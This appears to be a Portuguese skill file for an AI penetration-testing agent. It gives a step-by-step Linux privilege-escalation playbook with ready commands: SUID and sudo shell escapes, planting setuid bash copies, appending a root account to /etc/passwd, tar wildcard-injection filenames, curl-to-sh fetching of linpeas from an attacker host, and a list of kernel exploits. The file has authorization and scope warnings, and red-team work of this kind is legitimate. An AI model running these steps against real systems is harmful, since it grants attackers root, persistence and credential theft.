---
name: linux-privesc
description: Escalada de privilegio local em host Linux - enumeracao (linpeas/pspy), SUID/SGID e GTFOBins, abuso de sudo, capabilities, cron/timers, PATH hijack, grupos perigosos, NFS, wildcard injection e exploits de kernel atuais (PwnKit, DirtyPipe, nf_tables, GameOver(lay), Looney Tunables).
license: Apache-2.0
metadata:
  author: anubis
  category: privilege-escalation
---

# Escalada de privilegio local - Linux

> Só com autorizacao. Nada aqui vale fora do escopo/RoE carregado em
> ``anubis.guard``. Se o alvo nao esta in-scope, pare.

## Quando usar
Use quando voce ja tem execucao de comando como usuario sem privilegio num host
Linux - shell de servico web, SSH com credencial fraca, RCE, conta de servico - e
precisa virar root naquele host especifico. Nao e sobre o dominio nem sobre a
aplicacao web publicada na frente: o objetivo aqui e transformar um usuario comum
ou uma conta de servico em root na propria maquina, explorando ma configuracao
local ou kernel vulneravel. Quando o root sai, encadeie com `active-directory` se o
host estiver integrado ao dominio e com `netexec` para pivotar com o que coletou.

## Pré-requisitos / escopo
- Engajamento com escopo e autorizacao validos (``anubis.guard.scope``); o host ja
  comprometido precisa estar in-scope antes de qualquer acao local.
- Shell ou execucao de comando no alvo (mesmo cega) e um diretorio gravavel
  (ex.: ``/tmp``, ``/dev/shm``) para subir o arsenal servido de ``/opt/privesc``.
- Perfil de ruido e budget definidos (``quiet``/``balanced``/``aggressive``).
  Exploit de kernel so em perfil que permita acao intrusiva e com approval: pode
  derrubar o host.

## Procedimento
Privesc local em Linux quase nunca e corrupcao de memoria sofisticada: na imensa
maioria dos casos e ma configuracao. Um binario SUID que respeita o PATH, uma regra
de sudo permissiva, uma capability esquecida, um cron rodando script gravavel ou
uma associacao de grupo perigosa ja basta para levar um usuario comum a root.
A ordem de trabalho e sempre a mesma: enumere de forma exaustiva primeiro, confirme
o vetor manualmente antes de concluir, e so parta para exploit de kernel quando nao
houver ma configuracao explotavel e o perfil permitir. Barulho e risco crescem
nessa mesma ordem, entao esgote o lado silencioso antes.

### Fase 0 - Orientacao rapida
```
id; sudo -n true 2>/dev/null && echo "pode sudo sem senha"
uname -a; cat /etc/os-release; hostnamectl 2>/dev/null
cat /proc/version; arch
ps aux --forest; ss -tulpn 2>/dev/null || netstat -tulpn
```
Anote: usuario atual e grupos, versao exata de kernel e distro, servicos locais
(bancos, agentes) ouvindo em loopback, e se ha outros usuarios logados. Essa foto
inicial define o resto: o kernel exato governa quais CVEs valem, os grupos ja
podem ser o vetor, e servico em loopback costuma ser porta de entrada para outra
identidade ou outra escalada.

### Fase 1 - Enumeracao
Rode o enumerador automatico e, em paralelo, confira os vetores manuais; nao
confie apenas na saida colorida do linpeas - ele aponta candidatos, voce confirma.

**linpeas (PEASS-ng, servido de `/opt/privesc`)**
```
# agente serve /opt/privesc/linpeas.sh ao alvo; no alvo:
cp /caminho/servido/linpeas.sh /tmp/lp.sh && chmod +x /tmp/lp.sh
/tmp/lp.sh -a 2>&1 | tee /tmp/linpeas.txt      # -a = all checks
# sem tocar o disco:
curl -fsSL http://<ATACANTE>/linpeas.sh | sh
```
Leia as secoes marcadas 95% (vermelho/amarelo) primeiro: SUID incomum, sudo,
capabilities, cron, caminhos gravaveis no PATH e CVEs de kernel sugeridos. O `tee`
guarda a saida crua em ``/tmp`` para virar evidencia depois; a variante via `curl`
roda sem escrever o script no disco quando voce quer manter o host limpo.

**pspy (processos e cron sem ser root, servido de `/opt/privesc`)**
```
cp /caminho/servido/pspy64 /tmp/pspy && chmod +x /tmp/pspy
/tmp/pspy -pf -i 1000      # mostra processos e eventos de arquivo em tempo real
```
pspy revela cron jobs, timers e tarefas disparadas por root sem precisar ler
``/etc/crontab``: espere um ciclo completo e veja o que roda como UID 0. E a unica
forma confiavel de pegar job periodico que nao aparece em arquivo de crontab legivel
por voce - deixe rodando enquanto faz o resto.

**Enumeracao manual de alto sinal**
```
sudo -l 2>/dev/null                                  # regras de sudo
find / -perm -4000 -type f 2>/dev/null               # SUID
find / -perm -2000 -type f 2>/dev/null               # SGID
getcap -r / 2>/dev/null                               # capabilities
ls -la /etc/cron* /etc/cron.d 2>/dev/null; cat /etc/crontab 2>/dev/null
systemctl list-timers --all 2>/dev/null
cat /etc/passwd; ls -la /etc/passwd /etc/shadow       # gravaveis?
cat /etc/fstab /etc/exports 2>/dev/null               # NFS no_root_squash
env; echo "$PATH"                                     # PATH suspeito
find / -writable -type d 2>/dev/null | grep -vE '^/proc|^/sys'
```
Cada linha mapeia direto num vetor da Fase 2: rode todas e cruze a saida com o que
o linpeas marcou, porque o enumerador erra para os dois lados (marca o que nao serve
e perde o que serve).

### Fase 2 - Vetores de ma configuracao

#### SUID/SGID + GTFOBins
Todo binario SUID de dono root que permita executar comando, ler arquivo
arbitrario ou escrever arquivo e caminho potencial. Cruze a lista de
``find -perm -4000`` com o GTFOBins (secao ``suid``). Exemplos classicos:
```
# find com SUID:
./find . -exec /bin/sh -p \; -quit
# bash SUID mantendo privilegio:
./bash -p
# env/vim/less/nmap(--interactive)/cp/tar/python com SUID: ver GTFOBins
```
A flag ``-p`` do shell e essencial: sem ela o shell dropa o EUID e voce cai de volta
em usuario comum, achando que a tecnica falhou. Confira sempre a primitiva exata no
GTFOBins (exec, read ou write) antes de concluir que o binario serve.

#### Abuso de sudo
```
sudo -l
```
- **Binario via GTFOBins**: qualquer entrada ``(root) NOPASSWD: /usr/bin/X`` onde X
  tem escape no GTFOBins (secao ``sudo``) vira root direto. Ex.: ``sudo vim -c
  ':!/bin/sh'``, ``sudo less`` + ``!sh``, ``sudo awk 'BEGIN{system("/bin/sh")}'``,
  ``sudo tar cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh``.
- **LD_PRELOAD / LD_LIBRARY_PATH com `env_keep`**: se ``sudo -l`` mostra
  ``env_keep+=LD_PRELOAD``, compile um ``.so`` que chama ``setuid(0)`` em seu
  constructor e rode um comando sudo-permitido com ``sudo LD_PRELOAD=/tmp/x.so <cmd>``.
- **PATH relativo em script com sudo**: se o comando sudo-permitido chama outro
  binario sem caminho absoluto, faca PATH hijack (ver abaixo).
- **CVE-2021-3156 (Baron Samedit)**: heap overflow em ``sudoedit``/``sudo`` <1.9.5p2,
  exploravel por qualquer usuario local mesmo sem regra de sudo. Confirme
  ``sudo --version`` e so dispare o PoC publico se o perfil permitir (pode crashar).
- **CVE-2023-22809 (sudoedit)**: injecao via ``EDITOR``/``SUDO_EDITOR`` com ``--`` em
  sudo 1.8.0 a 1.9.12p1 permite editar arquivo arbitrario (ex.: ``/etc/sudoers``).
- **CVE-2025-32463**: ``sudo --chroot``/``-R`` em sudo 1.9.14 a 1.9.17 permite root
  local via resolucao de NSS em chroot controlado; confirme a versao exata.

A regra de ouro: leia o ``sudo -l`` linha por linha. O vetor mais limpo e o binario
NOPASSWD com escape conhecido, sem tocar em CVE. Os tres CVEs de sudo so entram se
nenhuma regra servir e a versao casar - e os que crasham ficam para perfil intrusivo
com approval.

#### Capabilities
```
getcap -r / 2>/dev/null
```
- ``cap_setuid+ep`` em python/perl/ruby/node: ``./python -c 'import os;
  os.setuid(0); os.system("/bin/sh")'``.
- ``cap_dac_read_search`` (le qualquer arquivo, ex.: ``/etc/shadow``),
  ``cap_dac_override`` (escreve), ``cap_sys_admin`` (frequentemente = root
  efetivo via mount/namespaces). Cruze com GTFOBins (secao ``capabilities``).

Capability e o SUID silencioso: nao aparece em ``find -perm -4000``, so em
``getcap``. Um interpretador com ``cap_setuid+ep`` e root imediato; os de leitura e
escrita exigem mais um passo (ler o shadow e quebrar, ou escrever no passwd).

#### Cron, timers e scripts gravaveis
- Script chamado por cron/timer de root e gravavel por voce: injete um payload
  (ex.: ``cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash``) e espere disparar.
- Wildcard em cron (ex.: ``tar``/``rsync``/``chown`` com ``*`` em diretorio
  gravavel): ver wildcard injection abaixo.
- Confirme a cadencia com pspy antes de concluir que um cron existe. Nao adianta
  plantar o payload sem saber se e quando a tarefa roda como root - o pspy e quem da
  essa confirmacao, nao o arquivo de crontab.

#### PATH hijack
Quando um binario privilegiado (SUID, sudo, cron) invoca outro comando sem
caminho absoluto, coloque um binario malicioso de mesmo nome num diretorio
gravavel a frente no PATH:
```
echo '/bin/bash -p' > /tmp/evil/ls && chmod +x /tmp/evil/ls
export PATH=/tmp/evil:$PATH
<dispara o binario privilegiado que chama `ls`>
```
So funciona quando o binario privilegiado chama o comando pelo nome puro; se o
caminho e absoluto (``/bin/ls``), o hijack nao pega. Confirme no script ou com
``strings``/``ltrace`` antes de montar o diretorio falso.

#### /etc/passwd e /etc/shadow gravaveis
- ``/etc/passwd`` gravavel: adicione um usuario root com senha conhecida:
  ```
  openssl passwd -1 -salt x senha123     # gera hash
  echo 'r00t:<hash>:0:0:root:/root:/bin/bash' >> /etc/passwd
  su r00t
  ```
- ``/etc/shadow`` legivel: extraia os hashes e quebre offline (hashcat/john).

Passwd gravavel e um dos vetores mais diretos que existe, mas tambem o mais visivel:
voce acabou de criar uma conta root persistente. Em engajamento de cliente, remova a
linha depois de provar e registre que ela existiu.

#### Grupos perigosos
- **docker**: ``docker run -v /:/mnt --rm -it alpine chroot /mnt sh`` monta o host
  inteiro e vira root.
- **lxd / lxc**: importe uma imagem alpine e monte ``/`` com ``security.privileged``
  para escrever em todo o host.
- **disk**: acesso cru ao device (``debugfs /dev/sda1``) le/escreve qualquer
  arquivo, inclusive ``/etc/shadow``.
- **adm**: le logs (``/var/log``) que costumam vazar credenciais.
- **video / shadow / sudo / wheel**: avalie caso a caso o que o grupo concede.

Pertencer ao grupo nao basta: ``docker`` precisa do daemon rodando e do socket
acessivel, ``lxd`` do daemon de pe. Confirme que o servico existe antes de reportar o
grupo como vetor - grupo listado sem daemon e falso positivo.

#### NFS no_root_squash
Se ``/etc/exports`` (ou o servidor NFS alcancavel) exporta com ``no_root_squash``,
monte o share como root a partir de uma maquina que voce controla, deixe um
binario SUID-root la e execute-o no alvo:
```
mount -t nfs <ALVO>:/export /mnt
cp /bin/bash /mnt/rootbash && chmod +s /mnt/rootbash
# no alvo: /export/rootbash -p
```
O truque e que, com ``no_root_squash``, o UID 0 do seu lado vira UID 0 no export:
voce cria um SUID-root pela montagem e so executa no alvo. Exige que voce tenha root
na maquina de onde monta.

#### Wildcard injection (tar / rsync / chown)
Quando um job de root roda ``tar``/``rsync``/``chown`` com ``*`` num diretorio
gravavel, crie arquivos cujo nome vira flag:
```
# tar: checkpoint-action
echo 'cp /bin/bash /tmp/rb; chmod +s /tmp/rb' > /dir/shell.sh
touch '/dir/--checkpoint=1'
touch '/dir/--checkpoint-action=exec=sh shell.sh'
```
O shell expande o ``*`` e passa os nomes de arquivo como argumentos; nomes que
parecem flag (``--checkpoint-action=...``) sao interpretados pelo ``tar`` como opcao,
nao como arquivo. Confirme com pspy que o job roda como root e qual o diretorio exato
antes de plantar.

### Fase 3 - Exploits de kernel (ultimo recurso, so com approval)
Quando nao ha ma configuracao exploravel e o perfil permite acao intrusiva, use o
sugeridor para casar a versao exata do kernel com um CVE e dispare o PoC publico.
Exploit de kernel pode travar o host: confirme autorizacao antes. A ma configuracao
sempre vem primeiro - e mais silenciosa, mais confiavel e nao derruba a maquina.

**linux-exploit-suggester (LES2, servido de `/opt/privesc`)**
```
cp /caminho/servido/linux-exploit-suggester.sh /tmp/les.sh && chmod +x /tmp/les.sh
/tmp/les.sh                 # casa `uname -r` com a base de CVEs
/tmp/les.sh --checksec      # mitigacoes do kernel (KASLR, SMEP/SMAP)
```

CVEs atuais de maior retorno (confirme kernel/distro e patch antes):
- **PwnKit (CVE-2021-4034)** - polkit ``pkexec``, root local em praticamente toda
  distro ate 2022, independe de versao de kernel. Primeiro a tentar.
- **DirtyPipe (CVE-2022-0847)** - kernel 5.8 a 5.16.11/5.15.25/5.10.102; sobrescreve
  arquivos read-only (ex.: ``/etc/passwd``) via pipe. Muito confiavel.
- **DirtyCow (CVE-2016-5195)** - kernels antigos (<4.8.3); race de copy-on-write.
- **nf_tables (CVE-2024-1086)** - use-after-free no netfilter, kernel 5.14 a 6.6;
  PoC publico estavel, root local.
- **GameOver(lay) (CVE-2023-2640 / CVE-2023-32629)** - OverlayFS no Ubuntu
  (kernels com patch distro-especifico); root local trivial em Ubuntu afetado.
- **Looney Tunables (CVE-2023-4911)** - buffer overflow no ``ld.so`` via
  ``GLIBC_TUNABLES``; glibc 2.34+ em varias distros, independe de kernel.

PwnKit e Looney Tunables nao dependem do numero do kernel (polkit e glibc), entao
valem mesmo em kernel recente - por isso PwnKit e a primeira tentativa. Os que casam
por faixa de kernel (DirtyPipe, nf_tables, GameOverlay) exigem conferir o backport da
distro: o numero do ``uname -r`` engana quando ha patch retrocompilado.

### Validacao
1. Mostre a ma configuracao exata (linha do ``sudo -l``, binario SUID, capability,
   cron, ACE de arquivo, versao vulneravel) com a saida crua da ferramenta.
2. Prove o privilegio obtido: ``id`` retornando ``uid=0(root)`` a partir do shell
   elevado, ou leitura de um arquivo so-root (ex.: ``/etc/shadow``).
3. Entregue a cadeia inteira: usuario inicial, vetor local, passo de escalada,
   acesso resultante, com comando e evidencia em cada salto.
4. Para exploit de kernel, registre a versao exata (``uname -r``), o CVE e o estado
   antes/depois; se o PoC crashar o host, reporte isso.

### Falsos positivos
- SUID marcado pelo linpeas que nao tem escape util no GTFOBins (binario proprio da
  distro sem primitiva de exec/leitura/escrita).
- ``sudo -l`` com ``NOPASSWD`` para binario sem escape conhecido.
- CVE de kernel sugerido pelo LES mas com patch de distro aplicado (backport): o
  numero do kernel engana; confira o changelog do pacote.
- Capability presente num binario que ja dropa privilegio internamente.
- Grupo docker/lxd listado mas sem o daemon rodando ou sem socket acessivel.

### Impacto
- Root no host: leitura/escrita de qualquer arquivo, dump de credenciais locais,
  persistencia, pivo para a rede interna e para outras contas.
- Acesso a segredos de aplicacao (``/etc/shadow``, chaves SSH, tokens, configs de
  banco) que viabilizam movimento lateral.

### Dicas de campo
1. Rode linpeas e pspy cedo e em paralelo: um varre estado, o outro pega cron/timer
   que so aparece com o tempo.
2. GTFOBins e a referencia canonica para SUID/sudo/capabilities: sempre cheque a
   primitiva exata (exec, read, write, shell) antes de concluir.
3. Prefira ma configuracao a exploit de kernel: e mais silencioso, mais confiavel e
   nao derruba o host.
4. ``bash -p`` / ``-p`` nos binarios: sem isso o shell perde o EUID elevado.
5. Em shell cego, use ``/opt/privesc`` servido pelo agente e escreva saida em
   ``/tmp`` para depois exfiltrar; valide com ``id > /tmp/proof``.
6. Combine com a skill ``active-directory`` quando o host Linux estiver integrado a
   dominio (SSSD/realmd) e com ``netexec`` para pivo em rede.

## Evidência a capturar
- Trecho da saida da ferramenta (linpeas/pspy/LES) com o comando exato que o gerou,
- A ma configuracao ou versao vulneravel com caminho e contexto,
- Prova de root (``id`` com uid=0 ou leitura de arquivo so-root), registrada no
  ``exploitation_graph``.

## Saída esperada
Confirmacao verificavel de root local (ou refutacao), com a cadeia completa do
usuario inicial ate uid=0, comandos, PoC minimo e evidencia vinculada ao finding.
